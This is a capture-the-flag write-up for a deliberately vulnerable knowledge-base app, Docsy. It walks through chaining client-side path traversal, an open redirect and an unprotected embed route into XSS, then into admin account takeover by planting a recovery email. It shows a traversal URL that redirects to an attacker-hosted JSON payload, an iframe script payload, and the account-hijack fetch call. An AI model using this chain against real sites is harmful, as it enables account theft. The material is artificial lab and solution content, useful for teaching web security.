# Writeup — Docsy CSPT → XSS → ATO

Flag: `flag{cspt_0p3n_r3d1r3ct_r3c0v3ry_3m4il_at0}` (configurable via `FLAG` in compose).

## The story

You are a user of Docsy, a team knowledge workspace. The workspace admin ("Alex Rivera",
`admin@docsy.local`) owns a private **Executive** workspace containing a locked document
with the flag. The admin's browser will open exactly one link you submit through the lab
harness (http://localhost:8090), logged in, for ~15 seconds.

You register with an email address whose inbox you control (signup verification is
mandatory — click the link you receive). All app mail goes through a real SMTP provider.
The admin's primary address is a **blackhole**: the mail layer skips it entirely, so no
message is ever delivered for it.

## Planted bugs

1. **CSPT** — `app/client/src/pages/PreviewPage.jsx`: the standalone preview route
   `/preview/*` concatenates the SPA route splat straight into a fetch:
   `fetch('/api/v1/preview/' + splat)`. Dot-segments are normalized by the browser, so
   the request can be walked out of `/api/v1/preview/` to any same-origin path.
2. **Open redirect** — `app/server/routes/misc.js`: `/go?to=<url>`, the outbound link
   tracker. The shared Markdown renderer (`app/client/src/markdown.js`) wraps every
   external http(s) link in rendered docs through it, so it is plainly visible in the
   UI (e.g. the style-guide link in "Engineering onboarding"). It redirects to any
   http(s) target with no allowlist.
3. **Trusted-response XSS sink** — the preview page renders the fetched JSON's `markdown`
   field with `marked` (raw HTML enabled) and **no client-side sanitization**, because
   the response is assumed to come from the trusted same-origin API. All *stored*
   content is HTML-stripped server-side at write time (`sanitize-html`, allowedTags: []),
   and normal doc views additionally run DOMPurify — so no stored XSS exists anywhere.
   The only way to feed raw HTML to the sink is to control the fetch *response*, i.e.
   redirect it off-origin.
4. **Strict CSP with one unprotected legacy route** — every app response carries
   `script-src 'self' 'nonce-…'` (inline handlers and injected scripts are dead),
   `frame-src 'self'`, `frame-ancestors 'self'`, `object-src 'none'`. The legacy
   `/embed?html=…` renderer ships **no CSP**. It is guarded so it cannot be used as a
   standalone XSS: the server requires a same-origin `Referer`, and the page only
   renders the payload when actually framed (`window.parent !== window` + same-origin
   `document.referrer`), injecting via `document.write` so scripts execute. A direct
   top-level visit — even from an app page — renders nothing.
5. **Recovery-email ATO flaw** — `POST /api/account/emails` adds a secondary email with
   **no password reauthentication** (primary-email change and password change *do*
   require the password). `POST /api/auth/forgot` resolves the account by the submitted
   address — **primary lookup first, then secondary** — and mails the reset link to
   **that matched address only**. Secondaries need no verification, and email uniqueness
   is per account, so an attacker can plant an address they control on the admin's
   account once they can act as the admin. Mail to the blackhole address (the admin
   primary) is skipped, never sent.
6. **Locked-doc elevation** — the flag doc is `sensitive`. Every content path (view,
   preview API, export, search snippets) requires a recent password confirmation
   (`POST /api/auth/confirm-password`, 10-minute elevation). The XSS cannot read the
   flag directly: it doesn't know the admin password. Only a full takeover works.

## The chain

### 0. Register and verify

Register with an inbox you control; click the verification link; log in. (Login is
blocked until verified. The seeded admin is pre-verified.)

### 1. CSPT → open redirect → attacker-controlled response

Run a server on the Docker host (reachable from the bot as `host.docker.internal`)
serving JSON with permissive CORS:

```
GET /payload.json
Access-Control-Allow-Origin: *
Content-Type: application/json

{"title":"Q3 planning notes","markdown":"<iframe src=\"/embed?html=…\"></iframe>"}
```

Submit to the harness:

```
http://localhost:3000/preview/..%2F..%2F..%2Fgo%3Fto%3Dhttp%3A%2F%2Fhost.docker.internal%3A9000%2Fpayload.json
```

The splat decodes to `../../../go?to=http://host.docker.internal:9000/payload.json`.
The client fetches `/api/v1/preview/../../../go?to=…`, which the browser normalizes to
`/go?to=…` (three `../` cancel `api/v1/preview`). `/go` 302s to the attacker server;
fetch follows the redirect cross-origin and reads the JSON thanks to the attacker's
`Access-Control-Allow-Origin: *`. (`connect-src 'self' http: https:` permits the hop;
script execution remains locked down.)

### 2. XSS via the CSP-less embed gadget

The rendered Markdown contains:

```html
<iframe src="/embed?html=%3Cscript%3E…%3C%2Fscript%3E"></iframe>
```

`frame-src 'self'` allows the iframe. `/embed` sees a same-origin Referer, the page sees
it is framed by the app, and `document.write` executes the payload with the admin's
HttpOnly session cookie (same-origin fetches include it automatically).

### 3. Session-riding ATO

The payload acts as the admin in-browser. The address it plants must be one the
attacker controls that is **not any account's primary email** — e.g. a plus-alias
`you+reset@yourprovider.com` (the attacker registered with `you@yourprovider.com`):

```js
fetch('/api/account/emails', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({ email: 'you+reset@yourprovider.com' })   // attacker-controlled alias
})
```

No password needed — that's the flaw. The attacker then, from their own machine:

1. `POST /api/auth/forgot {"email":"you+reset@yourprovider.com"}` — the alias is not a
   primary anywhere, so the secondary lookup resolves the **admin** account, and the
   reset link is mailed to the matched address: the alias, which lands in the
   attacker's own inbox. (Requesting the reset for `admin@docsy.local` instead would
   mail only the blackholed primary — nothing arrives. Using the attacker's *registered
   primary* as the planted address fails too: primary lookup wins and resolves the
   attacker's own account, so they'd just reset their own password.)
2. Open the reset link from their own inbox.
3. Set a known admin password via the reset form (`POST /api/auth/reset`).
4. Log in as `admin@docsy.local`, confirm the password (elevation), open the locked
   "Board compensation — Q4" doc in the Executive workspace → **flag**.

The victim did nothing but click the link. Every other step is attacker-side.

## Why shortcuts fail (verified by integrity-tests.js)

- **Stored XSS**: all user content (docs, titles, comments, workspace/user names) is
  HTML-stripped at write time; doc views also DOMPurify. CSPT onto any legitimate
  endpoint returns sanitized content — no HTML reaches the sink.
- **Direct `/embed` link**: top-level navigation renders nothing (framed check);
  cross-origin framing is rejected (Referer check) and app pages set
  `frame-ancestors 'self'`.
- **Reading the flag with the XSS alone**: locked-doc elevation blocks view, preview,
  export, and search; share links are refused for sensitive docs. The XSS never knows
  the admin password.
- **Reset-mail shortcut without XSS**: reset mail goes only to the address that resolved
  the account. The admin primary is a blackhole (never sent, and players don't control
  that inbox), so `forgot(admin@docsy.local)` delivers nothing. A player can list
  `admin@docsy.local` as their *own* secondary (per-account uniqueness), but primary
  lookup wins — admin resets still resolve to the blackholed primary, never to the
  player. Planting an attacker-reachable address on the admin account requires acting
  as the admin, i.e. the XSS. And the planted address must not be any account's primary:
  the attacker's own registered primary resolves to their own account first, so it can
  never hijack the admin reset.
- **Unverified-account abuse**: login requires email verification, so players must
  operate from inboxes they genuinely control; the admin is seeded verified and its
  address never receives mail.
- **Session theft**: cookies are HttpOnly; there is no token in localStorage.
- **CSRF from an attacker site**: SameSite=Lax cookies, no CORS headers on the API.
- **`javascript:` via `/go`**: only http(s) targets accepted.

Organizer caveat: with real SMTP, chain exclusivity assumes players cannot receive mail
for `ADMIN_EMAIL`. Never point it at a catch-all domain players control.

## Running the solution

```bash
./reset.sh
ATTACKER_EMAIL=you@yourprovider.com node solution/solve.js
```

The script registers the attacker, asks you to paste the signup-verification link,
fires the XSS through the bot (planting `ATTACKER_RESET_EMAIL`, default a plus-alias
`you+reset@…` of `ATTACKER_EMAIL`), triggers the admin reset via that alias, asks you to
paste the reset link from your inbox, then completes the takeover and prints the flag.
If your provider doesn't support plus-aliases, set `ATTACKER_RESET_EMAIL` to another
inbox you control that is not registered as any account's primary.

## Difficulty notes

Blackbox, no hints. Discovery path: the JS bundle reveals the splat→fetch concatenation;
`/go` is visible in rendered doc links; the CSP header and the CSP-less `/embed` route
are observable from responses. The UI copy stays natural and reveals nothing — players
must discover the password-less secondary-email addition and the matched-address reset
routing by exercising the API themselves (add a secondary, request a reset for it,
watch where the mail lands). The extra twist: the planted address must be an
unregistered alias, and the reset must be requested for that alias.
Expect a multi-hour solve for players new to CSPT.